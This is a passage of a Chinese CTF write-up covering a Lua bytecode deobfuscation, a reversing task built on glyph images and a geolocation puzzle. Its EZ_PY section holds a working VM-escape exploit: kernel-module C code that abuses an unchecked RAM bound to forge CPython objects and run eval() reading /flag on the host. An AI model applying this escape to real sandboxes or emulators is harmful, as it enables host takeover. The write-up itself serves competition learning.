   | 檔案 | 版本 | 內容 |
   |:--|:--|:--|
   | `capture-N.before.bin`（N=1..3） | v4 | 打亂 opcode + superinstruction |
   | `capture-N.after.bin`（N=1..3） | v5 | 再加上實體區塊重排（1）、register 座標（2）、兩者（3） |
   | `capture-N.luac`（N=1..3） | — | 對應的 stock Lua 5.1 chunk（正解） |
   | `capture-4.before.bin` / `.after.bin` | v5 / v8 | 同一支程式，after 多包一層 BRAID8 容器 |

   Live binary 全部是 v8。實測 stage 1 每次連線都是同一份（20 次連線 sha256 皆為 `aa2f3b0a…`），答錯只回 `{"type":"incorrect"}`，不給正解。

2. **找出關鍵：五層變換**

   由外到內共五層，要全部逆轉才能得到 stock Lua 5.1 bytecode：

   **(a) 外層 header**（20 byte）：`"ROULETTE"`、`u16 version`、`u16 n`、`u32 body 長度`、`u32 trailer 長度`。

   **(b) BRAID8 容器（v8）**：body 以 16 byte 為一個 cell，trailer `M` 以 `BRAID8\0\0` 開頭：

   | 位置 | 內容 |
   |:--|:--|
   | `M[8:12]` | 原始長度 |
   | `M[12:28]` | nonce（16 byte） |
   | `M[28]`、`M[29]` | `slope = M[28]^nonce[0]`、`bias = M[29]^nonce[1]` |
   | `M[30:46]` | `perm[j] = M[30+j]^nonce[(5j+3)&15]` |
   | `M[46:50]` | `program[r] = ROR8(M[46+r], r+1)^nonce[(3r+2)&15]` |
   | `M[50:52]` | cell 數 `nb` |
   | `M[52:]` | 每個 physical cell 一個 u16：遮罩過的「下一個 cell」索引 |

   尾表是一條 linked list。遮罩為 `LE16(nonce[2p&15], nonce[(2p+1)&15]) + p*0x9e37 + (p//8)*0x51ed`（mod 2^16），XOR 回去後 `0xffff` 是終點，從唯一沒有入邊的 cell 開始走訪，得到 logical 順序。每個 logical cell（編號 q）獨立解碼：

   ```python
   for j in range(16):                       # 逆外層
       v = ROR8(cell[perm[j]], q+j) ^ nonce[(q+j)&15]
       X[j] = (v - bias - 17*q - 29*j) * inverse(slope, 256) % 256
   for r in (3, 2, 1, 0):                    # 逆四輪相鄰 lane 變換
       op = program[r]; d = op&1; rot = (op>>1)&7; co = 2*(op>>4)+1
       for j in (range(15,0,-1) if d==0 else range(0,15)):
           nbr = j-1 if d==0 else j+1
           X[j] = (X[j] - (co*ROL8(X[nbr], rot) + nonce[(q+j+r)&15])) % 256
   ```

   **(c) V5 內層**：`header(20) | 打亂的 opmode 表(48) | Lua 5.1 chunk | trailer`。trailer 前 116 byte 是 seal：`salt[16] | check[2] | masked_stock_inverse[38] | encoded_catalog[60]`。

   - `masked_stock_inverse XOR SHAKE256(b"R4-stock"+salt+check)[:38]` → `inv[custom opcode] = stock opcode`。
   - catalog：`raw[i] = ROR8((enc[i]-salt[(5i+1)&15]-19i)%256, i+salt[i&15]) ^ salt[(7i+3)&15]`。前 50 byte 是 10 筆 `<BHH`（運算 0..4 = ADD/SUB/MUL/DIV/MOD、modulus、bias），後 10 byte 把 opcode 38..47 對到這 10 筆。
   - 每個 superinstruction 展開成三條：`OP A B C`、`ADD A A K(bias)`、`MOD A A K(modulus)`。

   **(d) 實體區塊重排**：seal 之後是 codebook，每個函式（依 DFS 順序）一筆 `u16 nblocks, u16 key, (u16 len, u16 next)*`。照 `next` 把 block 接回 logical 順序；`JMP`/`FORLOOP`/`FORPREP` 的目標是以實體位置計算的，重排與展開後要重算 sBx。

   **(e) register 座標**：codebook 的 `key` 低 byte 為 `mul`、高 byte 為 `add`，所有 register 欄位被換成 `r' = (r*mul + add) mod 256`，常數索引（≥256）與計數欄位不動。逆運算是 `r = (r' - add) * inverse(mul,256) mod 256`。

3. **排除的做法**

   | 做法 | 結果 |
   |:--|:--|
   | 用 capture 4 的明密文對黑箱分析 BRAID8（AES / ChaCha / RC4 / hash 串流 / PRNG、線性與仿射檢驗、區塊重排） | 全部不中。cell 內是四輪乘加與旋轉再加位置相關 nonce，單一樣本下與強加密無法區分 |
   | 把尾表當成排序鍵或 tweak | 方向錯。它看起來像「8 股等差數列加雜訊」，其實是索引加上隨位置線性增加的遮罩，唯一的離群值就是 `0xffff` 終點 |
   | 從 116-byte seal 直接找 catalog 欄位 | 不可行，內含 SHAKE256 遮罩與逐 byte 旋轉 |
   | 用 8 組 example 暴力搜 10 個 superinstruction | 組合數約 (5×27×27)^10，且中間值不可見 |
   | 多錄 live 樣本做多樣本分析 | stage 1 每次都是同一份 binary，沒有新資訊 |
   | 故意答錯看伺服器是否回正解 | 只回 `incorrect` |

   (b)、(c) 兩層最後是靠主辦方釋出的兩則免費 hint 才得知演算法；(a)、(d)、(e) 與 superinstruction 的展開形式是在 hint 之前從 capture 1–3 對照 `.luac` 自行還原的。

4. **利用方式**

   1. 讀 `binary` frame，Base64 解碼。
   2. BRAID8 解包得到 V5 binary。
   3. 解 seal，得到 opcode 反查表與 superinstruction catalog。
   4. 對每個函式：依 codebook 還原 logical 順序 → 逆 register 座標 → opcode 換回 stock → 展開 superinstruction（bias、modulus 以「值」在該函式的常數池中找索引）→ 重算跳躍偏移。
   5. 重新序列化成 stock Lua 5.1 chunk。
   6. 用自己寫的純 Python Lua 5.1 VM 載入，執行 main 取得全域函式 `evaluate`。
   7. **先用 8 組 example 驗證，全對才作答**；之後每題呼叫 `evaluate(a,b,c,d)` 回傳三個整數。

5. **偏移與數值的取得方式**

   - **BRAID8 欄位偏移與 cell 演算法**：來自 hint。驗證方式：`capture-4.after.bin` 解包後與 `capture-4.before.bin` 1458 byte 完全相同。
   - **尾表遮罩的確切形式**：hint 只說「nonce 中循環的兩個相鄰 byte，加上 physical index 與 group index，常數 0x9e37、0x51ed」。對 capture 4 列舉（nonce 索引取法 × byte 序 × XOR/加法 × 常數對調），只有 `nonce[2p], nonce[2p+1]`、little-endian、兩項皆加法 這一組能讓 92 個值全部落在 `[0,92) ∪ {0xffff}`。
   - **capture 4 的實際參數**：`slope=129`、`bias=157`、`perm=[10,9,14,0,3,12,2,15,13,8,7,5,6,4,11,1]`、`program=[0x3a,0xb1,0x0c,0xda]`、`nb=92`、起點 cell 8、終點 cell 5。
   - **catalog 紀錄格式 `<BHH>` 與「存值不存索引」**：hint 的格式字串在題目頁被吃掉了。把 capture 1–3 解出的紀錄與 `.luac` 對照確認，例如 capture 1 的 opcode 38 → 第 6 筆 `(2, 179, 164)`，對應 `.luac` 中的 `MUL; ADD K=164; MOD K=179`。
   - **`inv` 的方向**：capture 1 中 stock `MOVE`(0) 在 binary 裡是 opcode 24，解出的 `inv[24]=0`。
   - **register 仿射映射與適用欄位**：capture 2 的 before/after 逐指令比對。例如 main 的 key `0xacb7`，register 0 變成 172（`0*0xb7+0xac`）；統計每個 opcode 的 A/B/C 欄位後，被映射的正好是 Lua 5.1 語意上的 register 欄位。
   - **跳躍以實體位置計算**：capture 1、3 的 after 還原後與 `.luac` 逐 byte 相同才成立。
   - **整體驗證**：capture 1–3 的 before/after 共 6 個檔還原後皆與官方 `.luac` 逐 byte 相同；capture 4 還原結果等於 `capture-2.luac`；Python VM 與 `lua5.1` 對 4 支程式各 3000 組隨機輸入的輸出零差異。

6. **執行 script 取得 flag**

   ```bash
   python3 solve.py
   ```

   ```
   [21:13:31] stage 1 decoded OK, 8/8 examples match
   [21:13:31] stage 1 check 1 [8, 1, 20, 11] -> [21, 39, 10]
   [21:13:31] server: {"type": "correct", "stage": 1, "check": 1}
   ...
   [21:13:32] server: {"type": "stage_complete", "stage": 5, "elapsed_ms": 88}
   [21:13:32] server: {"type": "flag", "flag": "EOF{the_house_shuffled_my_opcodes_registers_blocks_and_last_two_braincells_lua_lua_xdddd}", "stage_ms": [137, 94, 102, 100, 88], "total_ms": 523}
   ```

   完整 script：`solve.py`（連線與作答）與 `roulette_core.py`（解包、還原、Lua VM），附在同一資料夾。每個 stage 的 binary、還原出的 `.luac` 與完整對話紀錄在 `runs/20261219_211331/`。


---

## 笔x巨獸巧計（rev）

- Flag：`EOF{R1v3r5_3mbr01d3r_th3_5pr1ng_w4t3r5_m0unt41n5_3nf0ld_th3_4utumn_du5k_45_0ld_dr34m5_f4d3_4ll_th1ng5_4r3_m4d3_n3w}`
- 解題者：謝瑋諺(Allen)

### 解題流程與思路

1. **觀察題目**

   題目提供 `chall.exe` 與資料夾 `scrolls/`（61 張檔名為 20 位 hex 的 PNG），沒有 remote。題目敘述：「你親自設置的『零號委託』，總不能只是一場心理疏導吧？」執行後印出 `input:`，輸入錯誤的 flag 會印 `Wrong!`。

   ```
   chall.exe: PE32+ executable (console) x86-64, for MS Windows, 8 sections（28 MB，stripped）
   strings：GHC RTS、JuicyPixels（Codec.Picture.Png）、cryptonite（Crypto.Hash.Blake2b）
   AST：'SFor 'SIf 'SPrint 'SReturn 'SSet 'ECall 'EIndex 'EBinary 'BAdd 'BMod 'BMul 'BSub 'CEq 'CNe 'CGt ...
   scrolls/*.png：寬 105 px、高 1420～10500 px 的直條卷軸，米色底
   ```

   `chall.exe` 內找不到 `input:`、`Wrong!` 這些字串，所以它只是一個直譯器（Haskell 寫的、類 Python 語言），**真正的程式寫在 scrolls 的圖片裡**。builtin 名稱在 exe 中只以 FNV-1a 64 雜湊存在（`0xcbf29ce484222325` / `0x100000001b3` 後面接一串比較常數），算回去是 `print len ord input range bytes …`。

2. **找出關鍵：把卷軸讀成程式**

   - **切格子**：每格 15×20 px、一列 7 格，由左到右、由上到下閱讀（數字會跨列連續，可以驗證閱讀方向）。
   - **三種 glyph**：
     - 灰色、反鋸齒的篆字（61 種）：關鍵字與語法 token。
     - 黑色、Bresenham 亂線（534 種，每種只出現在一個檔案）：區域變數。
     - 每檔最後一格的紅色印章：函式結尾。
   - **字面值**：四個角有小點的格子是字面值，**兩個 glyph 組成一個 ASCII 字元**。用 main 的 `input:`、`Wrong!`、`Successful!`、`len`、`ord` 當 crib 建出字元表。
   - **語法**是 prefix 形式（像文言文的「加 A 以 B」）：

     | glyph 序列 | 意義 |
     |:--|:--|
     | `g07 X g06 E` | `X = E` |
     | `g30 / g31 / g32 / g27  A g14 B g13` | `A+B` / `A*B` / `A%B` / `A-B` |
     | `g24 / g53 / g16  A g35 B` | `A!=B` / `A>B` / `A==B` |
     | `g38 A g40 i g39` | `A[i]` |
     | `g34 args ')' 名稱 g10` | 函式呼叫 |
     | `g52 it g12 v g51 … g41` | `for v in it:` |
     | `g46 cond THEN … ELSE … g43` | `if / else` |
     | `g36 E` | `return E` |
     | `g01 g00 '數字' g02`、`g01 g55 '字串' g02` | 字面值 |

   - **函式名與檔案的對應**：呼叫時用一個灰色 glyph 當函式名，但檔名是看不出意義的 hex。每個檔案都把**自己的名字**偷藏成一個多餘的 glyph，多半插在最後一個數字中間。例如 `6c09…` 的預設回傳值是 `26 g40 3`，代表這個檔案叫 g40、數值是 263。刪掉那個 glyph 之後整檔才 parse 得過，用這個方式找出全部 61 個對應。

   翻譯後的 main（`1b38…`）：

   ```python
   v50 = input('input:')
   if len(v50) != 115:
       print('Wrong!'); return 0
   v64 = [62329]
   v65 = f_g33(v50, v64); v68 = f_g47(v50, v64); ...; v76 = f_g43(v50, v64)   # 10 個檢查
   v77 = v65 + v68 + ... + v76
   if v77: print('Successful!')
   else:   print('Wrong!')
   ```

   真正有效的檢查 `f_g43`（`9ad6…`，節錄）：

   ```python
   def f_g43(s, k):
       seed = k[0]; fail = 0
       fail += (seed != 23443)                 # 入口 seed 必須是 23443（由前面 9 個函式串接算出）
       recs = f_g23() + f_g50()                # 兩個資料函式，共 115 筆 5-tuple
       st = (115 + seed) % 281; cnt = [0]*115
       for i, r in enumerate(recs):
           sel = (r[2] - (st + i*226)) % 7
           pos = (r[0] - (st + i*5)) % 115; cnt[pos] += 1
           c = ord(s[pos]); fail += (c > 127)
           out = f_g49(sel, c, (r[4] + st) % 281)   # switch 型 helper：(c - a + st + b) % 281
           fail += (out != r[3])
           st = (out + r[1]) % 281
       fail += sum(x != 1 for x in cnt)         # 每個位置剛好用一次
       fail += not f_g27(st, 158, 281)          # 最後狀態檢查
       k[0] = (st*43621 + seed + 57199) % 65521
       return int(not fail)
   ```

   每筆記錄只牽涉一個字元，而且狀態 `st` 只跟已經決定的字元有關，所以可以逐字元求解。

3. **排除的做法**

   | 做法 | 結果 |
   |:--|:--|
   | wine 執行 `chall.exe` 做動態分析 | 環境的 wine 9.0 在 ntdll 初始化就 `free(): invalid pointer`，改成靜態分析 |
   | 在 exe 裡找 glyph 字型 / 模板 / 壓縮資料，想逆出辨識方式 | 都沒有；直接從卷軸本身推語意比逆 GHC 快得多 |
   | 用 md5 / sha / blake2b(digest_size=10) 對 glyph 像素或 CJK 字元算檔名 | 對不上；改用「檔案內藏的名字」建立對應 |
   | 一開始猜 g31 = 減、g27 = 乘 | 第一筆記錄解出 `'V'`（`flag{` 的位置應該是 `'{'`）。暴力列舉 g31 / g32 / g27 的運算子後，只有「g31 = 乘、g27 = 減」能連續解 40 筆 |
   | 依 main 的呼叫順序把 10 個檢查函式都解完 | 其中 9 個是誘餌：各自拼出一串假的 `flag{uuid}`，但第 41 筆記錄一定無解，永遠回傳 0；main 只要總和非 0，所以只需要讓 g43 通過 |

4. **利用方式**

   1. `solve.py` 把每張圖切格子，以二值化後的字形分群（灰字依出現次數編號 g00～g60），轉成 token 串。
   2. 依 NAMES 表刪掉每個檔案藏的函式名，用 recursive descent parser 翻成 Python（全文輸出到 `work/prog.py`）。
   3. 執行 `f_g43` 時，輸入換成 lazy string：讀到還沒決定的位置就丟 `Need(pos)`；`!=`、`>` 成立就丟 `Fail`（在檢查函式裡兩者都代表「失敗 +1」）。
   4. 收到 `Need(pos)` 就對該位置試 0x20～0x7e。能讓程式往下走到下一個 `Need` 或執行完畢的字元就是答案；115 步每一步的候選都**剛好唯一**。
   5. 最後用非嚴格模式跑完整個 main（包含 9 個誘餌函式改 seed 的串接），確認到 g43 時的 seed 正好是 23443、印出 `Successful!`、回傳 1。

5. **偏移與數值的取得方式**

   - 格子大小 15×20、一列 7 格：圖寬 105 = 7×15；對每張圖的 row / column 墨水分布做投影，空白剛好落在 15 與 20 的倍數。
   - 數字字元表（`0=g09g10 … 9=g29g27`）：從字頻（2 位數不以 0 開頭、3 位數只以 1/2/3 開頭）推出，再用解出的模數都是質數（263、293、311、313、307、281、269、277、257、271、283）和 Adler 模數 65521 驗證。
   - 運算子對應：g30 用在兩個 list 相接（`v225 = g01() + g05()`），所以是加；g31 / g32 / g27 是暴力列舉 6³ 種語意，在 g33 檢查上能連續解出的只有「乘 / 餘 / 減」。
   - 函式名對應表 NAMES：對每個檔案，逐一刪掉單一 glyph，看哪一個刪掉後整檔可 parse 到 SEAL（`solve.py` 內附完整表）。
   - g43 的 seed 23443、模數 281 / 115 / 7、record 欄位順序：全部直接讀自翻譯後的 `work/prog.py`（`python3 solve.py DUMP` 產生）。
   - FNV-1a 常數與 builtin 雜湊：`.text` 中 0x1409ad309 起的 `movabs`。

6. **執行 script 取得 flag**

   ```bash
   python3 solve.py          # 加上 DUMP 會另外輸出 work/prog.py
   ```

   ```
   input:Successful!
   main() return = 1
   EOF{R1v3r5_3mbr01d3r_th3_5pr1ng_w4t3r5_m0unt41n5_3nf0ld_th3_4utumn_du5k_45_0ld_dr34m5_f4d3_4ll_th1ng5_4r3_m4d3_n3w}
   ```

   完整 script：`solve.py`（附在同一資料夾）


---

## EZ_PY（misc）
- Flag：`EOF{so_why_u_write_a_VM_with_python_for_your_programming_class_what_a_dumb_design:(((((}`
- 解題者：呂安晨

### 解題流程與思路

1. **觀察題目**

   題目提供：`Image-ctf`、`Dockerfile`、`compose.yml`、`jail.sh`、`launch.sh`、`solve_pow.py`、initramfs `rootfs-ctf.cpio`，以及資料夾 `pyvm/` （11 個 VM 支援檔案、`devices/` 有 9 個虛擬裝置實作、`native/` 含有 python loader 和 C 執行核心、`net/` 有 3 個網路模組）。
   題目敘述：「I think I messed up my programming assignment.」，並且「each team may only launch up to 5 instances.」，連線方式為 `nc chals1.eof.ais3.org 24860`。

   連線後，題目要求找十進位整數 `answer`，使 `sha256(prefix + answer)` 的十六進位結果以 5 個 `0` 開頭。每次連線的 prefix 都不同，要用 `solve_pow.py` 重新求解。
   
   ``` bash
   python3 solve_pow.py '當次的prefix' 5
   ```
   通過 PoW 後，輸入 CTFd 的 token，服務會啟動一台限時約 15 分鐘的 guest。
   ``` bash
   [+] authenticated (team:40)
   [+] launching instance 1/5 (yours alone; ~15 min, then 60m cooldown)
   ```


2. **找出關鍵：沒有檢查 RAM 上界**

   host 端 `pyvm/native/core.c` 會在 `walk()` 裡檢查 page table 項目的位置，卻沒有檢查葉節點轉譯後的 RAM offset 是否超過 guest RAM，因此 guest 可以透過 page table 映射讓 VM 存取超出 guest RAM 的 host 位址。
   ``` C
   u64 pa = (ppn << 12) | (va & ((1ULL << (12 + 9 * level)) - 1));
   if (pa < RAM_BASE || pte_addr >= h->ram_size)
      return T_IO;
   u64 off = (pa & ~4095ULL) - RAM_BASE;
   *off_out = off + (va & 4095);
   ```
   
   host 另有 SIGSEGV/SIGBUS handler，若 fault 位址在 RAM mmap 起點往後 1 TiB 的範圍內，會用 MAP_FIXED 分配可讀寫的匿名記憶體後重試，使超出 RAM 的讀寫不一定會立刻使 host 程序崩潰，形成可利用的記憶體存取情境。

3. **排除的做法**

   | 做法 | 結果 |
   |:--|:--|
   | 看到 `uid=0` 後直接找 host `/flag` | root 權限屬於 guest，host 的 `/flag` 不在 guest 檔案系統裡 |
   | 用 guest 的 `/proc/self/maps` 找 host Python 位址 | 看到的是 guest 行程映射，無法直接視為 host 的記憶體映射 |
   | 把 host 位址寫死 | host ASLR 位址會變動，需要在執行時掃描定位 |

4. **利用方式**

    1. 映射超出 guest RAM 的實體位址

        `launch.sh` 在 host 上啟動`pyvm/` 裡的 python VM。Machine 以 `mmap` 建立 guest RAM，並建立負責執行 guest 指令的 `CPU` 物件，`CPU.__init__()` 又用 `ctypes.c_char.from_buffer(machine.ram)` 建立 `_ram_ref`，把 RAM 緩衝區位址交給 native core。也就是說，guest RAM 和 VM 執行狀態都由 host 上的 python 程序管理。以下的完整程式碼見 `escape.c`。
    
        - 建立越界讀寫視窗
        
           呼叫 `ioremap()`，建立從 guest RAM 結尾往後的映射範圍。`walk()` 對這個範圍的存取會越過 `machine.ram` 緩衝區。
        
            ``` C
            #define RAM_BASE   0x80000000ULL
            #define SCAN_START (48ULL << 20)
            #define SCAN_END   (256ULL << 20)

            static bool in_window(u64 base, u64 addr, u64 n)
            {
                u64 start = base + SCAN_START;
                u64 size = SCAN_END - SCAN_START;
                u64 off;

                if (addr < start) return false;
                off = addr - start;
                return off <= size && n <= size - off;
            }

            ...

            // escape_init()
            const u64 len = SCAN_END - SCAN_START;
            void __iomem *p = ioremap(RAM_BASE + SCAN_START, len);
            ```
        - 取得 RAM 緩衝區的 host 位址
        
           `CPU.__init__()` 將 CData 參照保存在 `CPU._ram_ref`。掃描符合該物件配置的資料，讀取其中的 buffer 指標，取得 RAM 緩衝區的 host 位址。。
            
            ``` C
            for (i = 0; i + 56 < len; i += 8) {
                u64 ref = readq(p + i), type, candidate;

                if (ref < 1 || ref > 32) continue;
                type = readq(p + i + 8);
                if (!userptr(type)) continue;

                candidate = readq(p + i + 16);
                if (!userptr(candidate) || (candidate & 0xfff)) continue;

                if (readl(p + i + 24) != 0 || readq(p + i + 32) != 0 ||
                    readq(p + i + 40) != 1 || readq(p + i + 48) != 0)
                    continue;

                ram = candidate;
                cdata_off = SCAN_START + i;
                break;
            }
            ```
        
        - 沿著 VM 物件關係找到執行中的 frame
        
            用 `_ram_ref` 與 `CPU` 的關聯找到 CPU，再從 CPU 找到 `Machine`。
            ``` C
            if (rd64(p, ram, addr) != refobj || addr < 64) continue;

            candidate = addr - 64;
            if (rd64(p, ram, candidate + 64) != refobj) continue;

            m = rd64(p, ram, candidate + 24);
            if (!userptr(m) || rd64(p, ram, m + 24 + 5 * 8) != candidate) continue;

            cpu = candidate;
            machine = m;
            ```
            找到目前執行中的 `Machine.run` frame，再從 frame 的 builtins 找到 `eval`。
            
            ``` C
            if (rd64(p, ram, addr) == cpu && addr >= 16 && rd64(p, ram, addr - 16) == machine)
            {
                u64 f = addr - 88;

                if (rd64(p, ram, f + 72) == machine && rd64(p, ram, f + 88) == cpu)
                {
                    frame = f;
                    break;
                }
            }
            ```
            
        
        - 建立 payload 字串並改寫下一次呼叫

            在 RAM 基底建立 payload 字串，調整計時器狀態後，把 `CPU.run_batch` 改為綁定 payload 的 `eval`，並將 frame 的 `batch` 設為 globals。下一輪呼叫便會執行 `eval(payload, globals)`。
            
            `code` 是要交給 eval 執行的 python expression。
            
            ``` C
            static const char code[] = "((f:=__import__('sys')._getframe(1).f_locals),setattr(f['cpu'],'mtime',-2),setattr(f['cpu'],'mie',0),setattr(f['cpu'],'mip',0),setattr(f['con'],'quit_requested',1),print(open('/flag').read()),1)[6]";
            ```
            把 `code` 寫入偽造的 Unicode 物件。
        
            ``` C
            payload_obj = ram + FAKE_OFF;
            fake = ioremap(RAM_BASE + FAKE_OFF, PAGE_SIZE);

            writeq(1000, fake);
            writeq(unicode_type, fake + 8);
            writeq(code_len, fake + 16);
            writeq(~0ULL, fake + 24);
            writeq(0x64, fake + 32);

            for (i = 0; i < code_len; i++)
                writeb((u8)code[i], fake + PY_HEADER + i);
            writeb(0, fake + PY_HEADER + code_len);
            ```
            最後將 bound method 指向 `eval` 與 payload，並把 frame 裡的 `batch` 改成 globals。
            ``` C
            wr64(p, ram, m64 + 16, 26);
            wr64(p, ram, method_obj + 16, eval_obj);
            wr64(p, ram, method_obj + 24, payload_obj);
            wr64(p, ram, frame + 72 + 7 * 8, globals_obj);
            ```
    
    2. 編譯 guest kernel module
    
        使用相符的 kernel source、RISC-V cross compiler 和外部模組設定後，執行
        ``` bash
        cp escape.c kmod/escape.c

        KBUILD_MODPOST_WARN=1 make -C linux-6.18.10 ARCH=riscv CROSS_COMPILE=riscv64-linux-gnu-  O=kobj M=kmod modules

        cp kmod/escape.ko .
        ```
    
    3. 放入 guest
       在 guest root shell 中，把 `escape.ko.gz.b64` 輸入於終端。
       ```
       base64 -d <<'EOF' | gzip -dc > /tmp/escape.ko
        <貼上完整的 escape.ko.gz.b64 內容>
        EOF
       ```
   

5. **偏移與數值的取得方式**

    | 項目 | 取得方式 |
    |---|---|
    | RAM 大小與掃描起點 | 從 `jail.sh` 確認 RAM 大小，掃描從 `RAM_BASE` + RAM 大小開始 |
    | CData 的 `+16` | 對照題目使用的 ctypes 物件配置，確認 buffer 指標欄位 |
    | CPU、Machine 的欄位位置 | 在相同 CPython 版本的本機 VM 中檢視物件記憶體 |
    | frame、globals、builtins 與 locals 偏移 | 對照 CPython 3.13 frame 配置，並檢視 `Machine.run` 的 frame locals，並與該 frame 參照比對 |
    | `eval` 的位址 | 從目前 frame 的 builtins 字典掃描 |
    | bound method 的欄位 | 對照 CPython 3.13 的 `PyMethodObject` 配置 |
    | Unicode 物件欄位 | 對照 CPython 3.13 compact ASCII Unicode 配置 |
    | MIE 與計時器數值 | 檢視 CPU 與 CLINT 狀態，再依 CPython 3.13 `PyLong` tag、digit 配置確認模組修改的欄位和值。 |

6. **執行 script 取得 flag**

   ```sh
   wc -c /tmp/escape.ko
   insmod /tmp/escape.ko
   ```
   ``` bash
   [  574.927491] escape: loading out-of-tree module taints kernel.   
   ABCDE00000000081b835000000000081b8650F0000000008194310GX00000000000000020000000008200000000000000001f150X000000000000000100000000082000000000000000121a90X000000000000000500000000082000000000000000122390X000000000000000100000000082000000000000000122e30X000000000000000100000000082000000000000000123490X00000000000000020000000008400000000000000009dbb0X00000000000000020000000008400000000000000009fd70X0000000000000006000000000840000000000000000b1850HIKMNLEOF{so_why_u_write_a_VM_with_python_for_your_programming_class_what_a_dumb_design:(((((}
   ```
    完整執行檔：`escape.ko`

---

## travel4 （misc）

- Flag：`EOF{35.7207_139.7205}`
- 解題者：呂安曦

### 解題流程與思路
1. **觀察題目**
   🛫Better not to overthink it, right?
flag format: EOF{LATITUDE_LONGITUDE} the fourth decimal place (ex: EOF{25.0340_121.5645})
   並提供一張照片，放大照片中央的說明牌
    ![image](https://hackmd.io/_uploads/HkiHsKyMmg.png)
    可以辨認出「雑司が谷地域」和「旧宣教師館の歴史」--> 推測是東京都豐島區的「雑司が谷旧宣教師館」
2. **找出座標**
    google 地圖搜尋`雑司が谷旧宣教師館`，選擇街區編號，並在地圖位置上右鍵複製座標：`35.72071381216506, 139.72057764870723`，按照題目的要求取小數 4 位，無條件捨棄得到 flag
3. **失敗嘗試**
    1. 選擇到館的位置 `35.7207..., 139.7206...` 發現是錯的
    2. 座標的小數 4 位用四捨五入`35.7207, 139.7206`
